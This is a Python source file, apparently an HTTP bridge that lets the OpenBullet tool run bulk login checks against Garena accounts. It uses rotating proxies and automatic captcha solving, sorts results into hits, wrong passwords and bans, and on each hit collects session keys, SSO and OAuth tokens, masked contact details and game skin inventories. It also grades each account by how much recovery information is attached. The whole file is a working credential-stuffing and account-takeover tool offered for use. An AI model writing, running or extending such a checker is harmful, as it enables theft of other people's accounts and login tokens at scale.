#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
garena_api.py — API login thay cho 163.61.111.200:5832
Engine: garena.py (TCP + protobuf + XTEA tới mconnect.gxx.garenanow.com:19000)

VÌ SAO PHẢI CÓ BRIDGE:
  garena.py login bằng TCP, không phải HTTP. Config OpenBullet chỉ gọi được HTTP.
  -> chạy file này lên, OpenBullet gọi http://127.0.0.1:5832/api/login...
  -> format trả về GIỐNG API cũ: {"code": 0, "session_key": "...", "sso_key": "..."}

CHẠY:
  python garena_api.py            (hoac double-click run_api.bat)

ĐỔI TRONG CONFIG (chỉ 1 dòng):
  CŨ: http://163.61.111.200:5832/api/login?username=<input.USERNAME>&password=<input.PASSWORD>&proxyhttp=<getRandomItemOutput>
  MỚI: http://127.0.0.1:5832/api/login?username=<input.USERNAME>&password=<input.PASSWORD>&proxyhttp=<getRandomItemOutput>

THAM SỐ NHẬN (alias linh hoạt):
  username | user | account | u
  password | pass | p
  proxyhttp | proxy | proxy_http
  info    = 0|1   (1 = lay them thong tin acc, cham hon)
  timeout = giay  (mac dinh 15)

CODE TRẢ VỀ (khop Keycheck trong config cua anh):
  0    = HIT
  101  = sai mat khau
  105  = tai khoan khong ton tai / username khong hop le
  173  = bi ban
  174  = bi ban bao mat
  3    = captcha -> RETRY
  -1   = loi mang / proxy chet / timeout -> RETRY
"""
from __future__ import annotations

import argparse
import importlib.util
import json
import os
import re
import sys
import threading
import time
import traceback
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse, parse_qs, unquote

HERE = os.path.dirname(os.path.abspath(__file__))

ENGINE = None
ENGINE_LOCK = threading.Lock()

PROXIES: list = []
PROXY_IDX = 0
PROXY_LOCK = threading.Lock()
USE_ROTATION = True
VERBOSE = True

DEFAULT_INFO = False
DEFAULT_TIMEOUT = 15

# engine status -> code ma config cu dang doc
STATUS_TO_CODE = {
    "HIT": 0,
    "INVALID": 101,      # sai pass
    "MISS": 101,         # sai pass (GXX khong check duoc)
    "NOT_FOUND": 105,    # acc khong ton tai
    "DIE": 105,
    "BANNED": 173,
    "SEC_BANNED": 174,
    "CAPTCHA": 3,        # retry
    "PROXY_FAIL": -1,
    "PORT_BLOCKED": -1,
    "TIMEOUT": -1,
    "ERROR": -1,
}

HIT_EXTRA = (
    "uid", "nickname", "region", "country", "country_code", "acc_country",
    "aov_name", "aov_rank", "aov_rank_stars", "aov_level", "aov_access_token",
    "sale_code", "kt_code", "napthe_token",
    "masked_email", "masked_phone", "email_v", "email_verified", "mobile_bound",
    "idcard", "authenticator_enable", "two_step_verify", "fb_linked", "fb_uid",
    "sso_key", "session_token", "tcp_session_key", "create_time", "last_login", "shell",
)


def log(*a) -> None:
    if VERBOSE:
        print(time.strftime("[%H:%M:%S]"), *a, flush=True)


# ── engine ──────────────────────────────────────────────────────────────────
def load_engine():
    global ENGINE
    if ENGINE is not None:
        return ENGINE
    with ENGINE_LOCK:
        if ENGINE is not None:
            return ENGINE
        path = os.path.join(HERE, "garena.py")
        if not os.path.isfile(path):
            raise RuntimeError("khong tim thay garena.py trong: " + HERE)
        spec = importlib.util.spec_from_file_location("garena_engine", path)
        mod = importlib.util.module_from_spec(spec)
        sys.modules["garena_engine"] = mod
        spec.loader.exec_module(mod)
        ENGINE = mod
        log("[engine] da nap garena.py")
        return ENGINE


# ── proxy ───────────────────────────────────────────────────────────────────
def parse_proxy_line(s: str):
    s = (s or "").strip().strip('"').strip("'")
    if not s or s.startswith("#"):
        return None
    s = re.sub(r"^(socks5h?|socks4a?|http|https)://", "", s, flags=re.I).strip()
    s = s.rstrip("/")
    parts = s.split(":")
    if len(parts) >= 4:
        try:
            port = int(parts[1])
        except ValueError:
            return None
        return (parts[0], port, parts[2], ":".join(parts[3:]))
    if len(parts) == 2:
        try:
            port = int(parts[1])
        except ValueError:
            return None
        return (parts[0], port, None, None)
    return None


def load_proxy_file(path: str) -> int:
    global PROXIES
    if not path or not os.path.isfile(path):
        return 0
    out = []
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            p = parse_proxy_line(line)
            if p:
                out.append(p)
    with PROXY_LOCK:
        PROXIES = out
    return len(out)


def next_proxy():
    global PROXY_IDX
    if not USE_ROTATION or not PROXIES:
        return None
    with PROXY_LOCK:
        if not PROXIES:
            return None
        p = PROXIES[PROXY_IDX % len(PROXIES)]
        PROXY_IDX += 1
        return p


# ── ket qua ─────────────────────────────────────────────────────────────────
def _clean(s, n=300) -> str:
    s = str(s or "")
    # tranh lam Keycheck cua config bat nham chuoi "code": xxx trong detail
    s = s.replace('code":', "code: ").replace("code\\\":", "code: ")
    return s[:n]


def _format_skin_bucket(count: int, names) -> str:
    if not count:
        return "No Skin"
    items = [str(x) for x in (names or []) if x]
    return f"{count} [{', '.join(items)}]" if items else str(count)


def _format_skin_summary(skins: dict) -> str:
    if not isinstance(skins, dict) or not skins:
        return ""
    return (
        f"SS: {_format_skin_bucket(int(skins.get('ss') or 0), skins.get('ss_list'))} | "
        f"SSS: {_format_skin_bucket(int(skins.get('sss') or 0), skins.get('sss_list'))} | "
        f"Anime: {_format_skin_bucket(int(skins.get('anime') or 0), skins.get('anime_list'))} | "
        f"Other: {_format_skin_bucket(int(skins.get('other') or 0), skins.get('other_list'))}"
    )


def _compute_tinh_trang(r: dict) -> str:
    has_phone = bool(r.get("mobile_bound") or ("**" in str(r.get("masked_phone") or "")))
    has_email = bool(r.get("email_verified") or int(r.get("email_v") or 0) > 0 or ("**" in str(r.get("masked_email") or "")))
    has_cccd = "***" in str(r.get("idcard") or "")
    has_fb = bool(r.get("fb_linked") or r.get("fb_uid"))
    if not has_phone and not has_email and not has_fb:
        return "Acc Trắng Thông Tin"
    if not has_phone and has_email:
        return "Acc Dính Email"
    if has_phone and not has_email and not has_cccd:
        return "Acc Dính Mỗi Số"
    if not has_phone and not has_email and has_fb:
        return "Acc Dính FB"
    return "Acc Full"


def build_legacy(user: str, pw: str, r: dict, elapsed: float) -> dict:
    """Format giong API cu: {"code": 0, "session_key": "...", "sso_key": "..."}"""
    r = r if isinstance(r, dict) else {}
    status = str(r.get("status") or "ERROR").upper()
    code = STATUS_TO_CODE.get(status, -1)

    out = {
        "code": code,
        "status": status,
        "username": user,
        "password": pw,
        "detail": _clean(r.get("detail") or r.get("error") or ""),
        "elapsed": round(elapsed, 2),
    }

    if code == 0:
        out["session_key"] = str(r.get("session_key") or "")
        out["sso_key"] = str(r.get("sso_key") or "")
        out["uid"] = r.get("uid") or 0
        for k in HIT_EXTRA:
            if k in ("sso_key",):
                continue
            v = r.get(k)
            if v is None or v == "" or v == [] or v == {}:
                continue
            out[k] = v

        skins = r.get("aov_skins")
        if isinstance(skins, dict) and skins:
            out["total_skins"] = int(skins.get("total_skins") or 0)
            out["total_champs"] = int(skins.get("total_champs") or 0)
            out["cp"] = int(skins.get("cp") or 0)
            out["skin_summary"] = _format_skin_summary(skins)

        kt_raw = r.get("_kt_player")
        if isinstance(kt_raw, dict) and isinstance(kt_raw.get("banInfo"), dict):
            bi = kt_raw["banInfo"]
            if bi.get("banTime"):
                out["ban_time"] = bi.get("banTime")
            if bi.get("unbanTime"):
                out["unban_time"] = bi.get("unbanTime")

        out["tinh_trang"] = _compute_tinh_trang(r)

        # user_info: gia lap shape account.garena.com/api/account/init
        # -> neu account/init ben OB2 fail, dan DISABLED block do la Parse van doc duoc
        ui = {}
        if r.get("masked_phone"):
            ui["mobile_no"] = r.get("masked_phone")
        if r.get("masked_email"):
            ui["email"] = r.get("masked_email")
        if r.get("shell") is not None:
            ui["shell"] = r.get("shell")
        elif r.get("shells") is not None:
            ui["shell"] = r.get("shells")
        if r.get("acc_country"):
            ui["acc_country"] = r.get("acc_country")
        elif r.get("country_code"):
            ui["acc_country"] = r.get("country_code")
        if r.get("idcard"):
            ui["idcard"] = r.get("idcard")
        if r.get("email_v") is not None:
            ui["email_verify_available"] = bool(int(r.get("email_v") or 0) > 0)
        if r.get("authenticator_enable") is not None:
            ui["authenticator_enable"] = r.get("authenticator_enable")
        if r.get("fb_uid"):
            ui["fb_account"] = {"fb_uid": r.get("fb_uid")}
        if ui:
            out["user_info"] = ui

    return out


def build_modern(user: str, pw: str, r: dict, elapsed: float) -> dict:
    r = r if isinstance(r, dict) else {}
    status = str(r.get("status") or "ERROR").upper()
    out = {
        "hit": status == "HIT",
        "status": status,
        "username": user,
        "password": pw,
        "detail": _clean(r.get("detail") or r.get("error") or "", 500),
        "elapsed": round(elapsed, 2),
    }
    for k in HIT_EXTRA:
        v = r.get(k)
        if v is None or v == "" or v == [] or v == {}:
            continue
        out[k] = v
    out["raw"] = r
    return out


def _resolve_http_tokens(eng, r: dict, proxy) -> None:
    """Ensure r['session_key'] is an HTTP web session_key (not the 32-char TCP XTEA key)."""
    if not isinstance(r, dict) or str(r.get("status") or "").upper() != "HIT":
        return

    raw_sk = str(r.get("session_key") or "").strip()
    if raw_sk and not r.get("tcp_session_key"):
        r["tcp_session_key"] = raw_sk

    http_sk = str(r.get("_http_session_key") or "").strip()
    sso_key = str(r.get("sso_key") or "").strip()

    if not http_sk and sso_key and hasattr(eng, "_exchange_sso_key_for_session") and hasattr(eng, "_get_http_session"):
        try:
            sess = eng._get_http_session(proxy)
            if sess is not None:
                try:
                    sess.cookies.set("sso_key", sso_key, domain=".garena.com")
                except Exception:
                    pass
                ua = (
                    eng._random_android_browser_ua()
                    if hasattr(eng, "_random_android_browser_ua")
                    else "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0.0.0 Safari/537.36"
                )
                http_sk = str(eng._exchange_sso_key_for_session(sess, sso_key, ua) or "").strip()
                if not sso_key and hasattr(eng, "_cookie_get_ci"):
                    sso_key = str(eng._cookie_get_ci(sess, "sso_key") or "").strip()
                    if sso_key:
                        r["sso_key"] = sso_key
        except Exception:
            pass

    if not http_sk:
        http_sk = str(r.get("session_token") or "").strip()

    r["session_key"] = http_sk


def _do_check_fast(eng, user: str, pw: str, timeout: int, proxy) -> dict:
    """Fast login + CMD 442/278/439 tokens (~1-3s) without slow CMD 342/account_security retries."""
    t_sock = max(4, min(int(timeout or 8), 8))
    if proxy and hasattr(eng, "_proxy_tcp_alive") and not eng._proxy_tcp_alive(proxy, timeout=3):
        return {"account": user, "password": pw, "status": "PROXY_FAIL", "detail": "proxy tcp dead"}

    sock = None
    try:
        eng._begin_check_context(user, pw, 0)
        if proxy:
            sock, _ = eng._connect_garena_via_proxy(proxy, t_sock)
        else:
            sock = eng._make_fast_socket(t_sock)
            sock.connect((eng._resolve_host_ip(), eng.PORT))

        rand_key = os.urandom(16)
        sock.sendall(eng._build_frame(eng.CMD_LOGIN_PREPARE, eng._build_login_prepare(user, rand_key)))
        hdr, body = eng._recv_cmd_frame(sock, eng.CMD_LOGIN_PREPARE, max_tries=5)
        rc = hdr.get(5, 0)

        if rc == 3 and getattr(eng, "ddddocr", None) is not None:
            for _ in range(3):
                ckey, ctext = eng._solve_garena_captcha(proxy_dict=eng._get_http_proxies(proxy))
                if not ckey or not ctext or len(ctext) < 5:
                    continue
                sock.sendall(eng._build_frame(
                    eng.CMD_LOGIN_PREPARE,
                    eng._build_login_prepare(user, rand_key, captcha_key=ckey, captcha=ctext),
                ))
                hdr, body = eng._recv_cmd_frame(sock, eng.CMD_LOGIN_PREPARE, max_tries=5)
                rc = hdr.get(5, 0)
                if rc != 3:
                    break

        if rc != 0:
            if rc in getattr(eng, "_PREPARE_HTTP_FALLBACK_CODES", (3, 101, 105, 174)) and getattr(eng, "HAS_REQUESTS", False):
                try:
                    sock.close()
                except Exception:
                    pass
                sock = None
                hr = eng._http_login_garena(user, pw, proxy=proxy, timeout=t_sock)
                if hr.get("access_token") or hr.get("session_key"):
                    out = {
                        "account": user, "password": pw, "status": "HIT",
                        "aov_access_token": hr.get("access_token") or "",
                    }
                    if hr.get("session_key"):
                        out["_http_session_key"] = hr["session_key"]
                    if hr.get("uid"):
                        out["uid"] = hr["uid"]
                    _resolve_http_tokens(eng, out, proxy)
                    return out
                ec = str(hr.get("error_code", "") or "")
                em = str(hr.get("error", "") or "")
                if ec in ("invalid_grant", "access_denied", "error_auth") or "password" in em.lower():
                    return {"account": user, "password": pw, "status": "INVALID", "detail": f"HTTP_SAI_PASS ({ec or em})"}
                if ec in ("account_not_exist", "error_account_not_exist"):
                    return {"account": user, "password": pw, "status": "NOT_FOUND", "detail": em or ec}
                if rc == 3:
                    return {"account": user, "password": pw, "status": "CAPTCHA", "detail": em or ec}
                return {"account": user, "password": pw, "status": "MISS", "detail": f"PREPARE={rc} {em or ec}"}

            status_map = {
                1: ("INVALID", f"WRONG_PASSWORD result={rc}"),
                2: ("NOT_FOUND", f"ACCOUNT_NOT_EXIST result={rc}"),
                3: ("CAPTCHA", f"PREPARE_CAPTCHA result={rc}"),
                4: ("BANNED", f"USER_BANNED result={rc}"),
                5: ("SEC_BANNED", f"SECURITY_BANNED result={rc}"),
            }
            st, dt = status_map.get(rc, ("MISS", f"PREPARE_FAIL result={rc}"))
            return {"account": user, "password": pw, "status": st, "detail": dt}

        prep_reply = eng._proto_decode(body)
        rkey = eng._proto_get(prep_reply, 1, b"")
        rdata = eng._proto_get(prep_reply, 2, b"")
        if not rkey or not rdata:
            return {"account": user, "password": pw, "status": "ERROR", "detail": "Empty LoginPrepareReply"}
        prep_data = eng._proto_decode(eng.xtea_decrypt(rdata, rkey))
        salt = eng._proto_get(prep_data, 1, b"")
        vcode = eng._proto_get(prep_data, 2, b"")
        salt = salt.decode("utf-8") if isinstance(salt, bytes) else salt
        vcode = vcode.decode("utf-8") if isinstance(vcode, bytes) else vcode

        login_body, xtea_key = eng._build_login(user, pw, salt, vcode)
        sock.sendall(eng._build_frame(eng.CMD_LOGIN, login_body))
        hdr, body = eng._recv_cmd_frame(sock, eng.CMD_LOGIN, max_tries=5)
        rc = hdr.get(5, 0)
        if rc != 0:
            return {"account": user, "password": pw, "status": "INVALID", "detail": f"LOGIN_FAIL result={rc}"}

        enc_reply = eng._proto_get(eng._proto_decode(body), 1, b"")
        if not enc_reply:
            return {"account": user, "password": pw, "status": "ERROR", "detail": "Empty LoginReply"}
        reply_decoded = eng._proto_decode(eng.xtea_decrypt(enc_reply, xtea_key))
        uid = eng._proto_get(reply_decoded, 1, 0)
        sk_bytes = eng._proto_get(reply_decoded, 2, b"")
        if not uid:
            return {"account": user, "password": pw, "status": "ERROR", "detail": "UID=0 in reply"}

        res = {
            "account": user, "password": pw, "status": "HIT", "uid": uid,
            "session_key": sk_bytes.hex() if isinstance(sk_bytes, bytes) else "",
        }
        if isinstance(sk_bytes, bytes) and len(sk_bytes) == 16:
            sock.settimeout(4)
            sso = eng._fetch_sso_key(sock, sk_bytes) or {}
            if sso.get("sso_key"):
                res["sso_key"] = str(sso["sso_key"]).strip()
            st = eng._fetch_session_token(sock, sk_bytes) or {}
            if st.get("session_token"):
                res["session_token"] = str(st["session_token"]).strip()
            s_url = eng._get_app_redirect_url(sock, sk_bytes, "https://sale.lienquan.garena.vn/login/callback")
            if s_url and "code=" in s_url:
                res["sale_code"] = s_url.split("code=", 1)[1].split("&", 1)[0]
            k_url = eng._get_app_redirect_url(sock, sk_bytes, "https://kientuong.lienquan.garena.vn/auth/login/callback")
            if k_url and "code=" in k_url:
                res["kt_code"] = k_url.split("code=", 1)[1].split("&", 1)[0]
            nap = eng._fetch_oauth_token(sock, sk_bytes, 10017) or {}
            if nap.get("access_token"):
                res["napthe_token"] = nap["access_token"]
            aov = eng._fetch_oauth_token(sock, sk_bytes, getattr(eng, "LIEN_QUAN_APP_ID", 100054)) or {}
            if aov.get("access_token"):
                res["aov_access_token"] = aov["access_token"]

        try:
            sock.close()
        except Exception:
            pass
        sock = None

        if res.get("aov_access_token") and hasattr(eng, "_fetch_weekly_profile"):
            try:
                wk = eng._fetch_weekly_profile(res["aov_access_token"], proxy) or {}
                if wk.get("name"):
                    res["aov_name"] = wk["name"]
                if wk.get("rank"):
                    res["aov_rank"] = wk["rank"]
                if wk.get("rank_stars") is not None:
                    res["aov_rank_stars"] = wk["rank_stars"]
            except Exception:
                pass

        _resolve_http_tokens(eng, res, proxy)
        return res
    except Exception as exc:
        return {"account": user, "password": pw, "status": "ERROR", "detail": f"{type(exc).__name__}: {exc}"}
    finally:
        if sock is not None:
            try:
                sock.close()
            except Exception:
                pass


def do_check(user: str, pw: str, info: bool, timeout: int, proxy, fast: bool = False) -> dict:
    eng = load_engine()
    if timeout <= 0:
        timeout = DEFAULT_TIMEOUT
    if fast:
        return _do_check_fast(eng, user, pw, timeout, proxy)
    if proxy and hasattr(eng, "_proxy_tcp_alive") and not eng._proxy_tcp_alive(proxy, timeout=3):
        return {"account": user, "password": pw, "status": "PROXY_FAIL", "detail": "proxy tcp dead"}
    r = eng.check_login(
        user, pw,
        timeout=int(timeout),
        fetch_info=bool(info),
        proxy=proxy,
        debug=False,
        acc_idx=0,
    ) or {"status": "ERROR", "detail": "empty result"}
    _resolve_http_tokens(eng, r, proxy)
    return r


# ── HTTP ────────────────────────────────────────────────────────────────────
def _first(params: dict, *names, default=""):
    for n in names:
        v = params.get(n)
        if isinstance(v, list) and v:
            return str(v[0]).strip()
        if isinstance(v, str) and v.strip():
            return v.strip()
    return default


def _truthy(v) -> bool:
    return str(v).strip().lower() in ("1", "true", "yes", "on", "y", "v")


def _valid_proxy_str(s: str) -> bool:
    return bool(re.match(r"^[0-9a-zA-Z\.\-_]+:\d{1,5}(:.+)?$", (s or "").strip()))


class Handler(BaseHTTPRequestHandler):
    server_version = "GarenaAPI/1.0"
    protocol_version = "HTTP/1.1"

    def log_message(self, fmt, *args):
        return

    def _write(self, code: int, obj: dict, legacy: bool = True) -> None:
        # legacy: json.dumps mac dinh (co space) de Parse LR "session_key": " cua config cu khop
        if legacy:
            body = json.dumps(obj, ensure_ascii=False).encode("utf-8")
        else:
            body = json.dumps(obj, ensure_ascii=False, separators=(",", ":")).encode("utf-8")
        try:
            self.send_response(code)
            self.send_header("Content-Type", "application/json; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Access-Control-Allow-Origin", "*")
            self.send_header("Connection", "close")
            self.end_headers()
            self.wfile.write(body)
        except Exception:
            pass

    def do_GET(self):
        u = urlparse(self.path)
        path = u.path.rstrip("/") or "/"
        params = parse_qs(u.query, keep_blank_values=True)

        if path in ("/", "/api/health", "/health"):
            self._write(200, {
                "ok": True,
                "engine": "garena.py",
                "proxies": len(PROXIES),
                "rotation": bool(USE_ROTATION and PROXIES),
                "info_default": DEFAULT_INFO,
            })
            return

        if path == "/api/login":
            self._handle_login(params)
            return

        m = re.match(r"^/api/login/([^/]+)/(.+)$", path)
        if m:
            params.setdefault("username", [unquote(m.group(1))])
            params.setdefault("password", [unquote(m.group(2))])
            self._handle_login(params)
            return

        # kieu cu: /api/login?...
        self._write(404, {"code": 130, "detail": "not_found", "path": path})

    def do_POST(self):
        u = urlparse(self.path)
        path = u.path.rstrip("/")
        params = parse_qs(u.query, keep_blank_values=True)
        try:
            n = int(self.headers.get("Content-Length") or 0)
            raw = self.rfile.read(n) if n > 0 else b""
        except Exception:
            raw = b""
        if raw:
            txt = raw.decode("utf-8", "ignore")
            try:
                js = json.loads(txt)
                if isinstance(js, dict):
                    for k, v in js.items():
                        params.setdefault(k, [str(v)])
            except Exception:
                for k, v in parse_qs(txt).items():
                    params.setdefault(k, v)
        if path == "/api/login":
            self._handle_login(params)
            return
        self._write(404, {"code": 130, "detail": "not_found", "path": path})

    def _handle_login(self, params: dict):
        user = _first(params, "username", "user", "account", "u", "USER", "USERNAME")
        pw = _first(params, "password", "pass", "p", "PASS", "PASSWORD")
        fmt = _first(params, "fmt", "format", default="legacy").lower()
        legacy = fmt not in ("json", "modern", "raw")

        if not user or not pw:
            self._write(200 if legacy else 400,
                        {"code": 130, "detail": "thieu username hoac password"} if legacy
                        else {"hit": False, "status": "BAD_REQUEST",
                              "detail": "thieu username hoac password"}, legacy)
            return

        info_raw = _first(params, "info", "fetch_info", "full")
        fast = info_raw.lower() == "fast" or _truthy(_first(params, "fast"))
        info = False if fast else (DEFAULT_INFO if info_raw == "" else _truthy(info_raw))

        try:
            timeout = int(_first(params, "timeout", default=str(DEFAULT_TIMEOUT)) or DEFAULT_TIMEOUT)
        except ValueError:
            timeout = DEFAULT_TIMEOUT

        pstr = _first(params, "proxyhttp", "proxy", "proxy_http", "PROXY")
        if pstr and _valid_proxy_str(pstr):
            proxy = parse_proxy_line(pstr)
        else:
            proxy = next_proxy()

        t0 = time.time()
        try:
            r = do_check(user, pw, info, timeout, proxy, fast=fast)
        except Exception as exc:
            log("EXC", user, repr(exc)[:180])
            traceback.print_exc()
            body = ({"code": -1, "status": "ERROR", "username": user,
                     "detail": _clean(f"{type(exc).__name__}: {exc}")}
                    if legacy else
                    {"hit": False, "status": "ERROR", "username": user,
                     "detail": _clean(f"bridge_error:{type(exc).__name__}:{exc}", 300)})
            self._write(200, body, legacy)
            return

        elapsed = time.time() - t0
        body = build_legacy(user, pw, r, elapsed) if legacy else build_modern(user, pw, r, elapsed)
        log(f"code={body.get('code', '-'):<5} {body.get('status', ''):<10} {user:<26} {elapsed:>5.1f}s "
            f"{(body.get('region') or body.get('detail') or '')[:36]}")
        self._write(200, body, legacy)


# ── main ────────────────────────────────────────────────────────────────────
def main() -> int:
    global USE_ROTATION, VERBOSE, DEFAULT_INFO

    ap = argparse.ArgumentParser(description="Garena login API (thay 163.61.111.200:5832)")
    ap.add_argument("--host", default="0.0.0.0")
    ap.add_argument("--port", type=int, default=int(os.environ.get("PORT") or 5832))
    ap.add_argument("--proxy-file", default=os.path.join(HERE, "proxies.txt"))
    ap.add_argument("--no-proxy", action="store_true", help="tat xoay proxy (chay direct)")
    ap.add_argument("--info", default="0", help="1 = fetch full info (cham hon)")
    ap.add_argument("--quiet", action="store_true")
    args = ap.parse_args()

    USE_ROTATION = not args.no_proxy
    VERBOSE = not args.quiet
    DEFAULT_INFO = _truthy(args.info)

    n = load_proxy_file(args.proxy_file) if USE_ROTATION else 0
    if USE_ROTATION and n == 0:
        log("[proxy] khong co proxies.txt -> chay direct")
    elif n:
        log(f"[proxy] {n} proxy, xoay vong moi request")

    try:
        load_engine()
    except Exception as exc:
        log("!! khong nap duoc engine:", exc)
        log("   -> de garena.py cung thu muc voi garena_api.py")
        return 1

    srv = ThreadingHTTPServer((args.host, args.port), Handler)
    srv.daemon_threads = True
    log("=" * 64)
    log(f"  API SAN SANG:  http://127.0.0.1:{args.port}/api/login")
    log(f"  Test nhanh:    http://127.0.0.1:{args.port}/api/health")
    log("  Trong config OpenBullet chi doi host 163.61.111.200 -> 127.0.0.1")
    log("=" * 64)
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        log("dung server")
    finally:
        srv.server_close()
    return 0


if __name__ == "__main__":
    sys.exit(main())
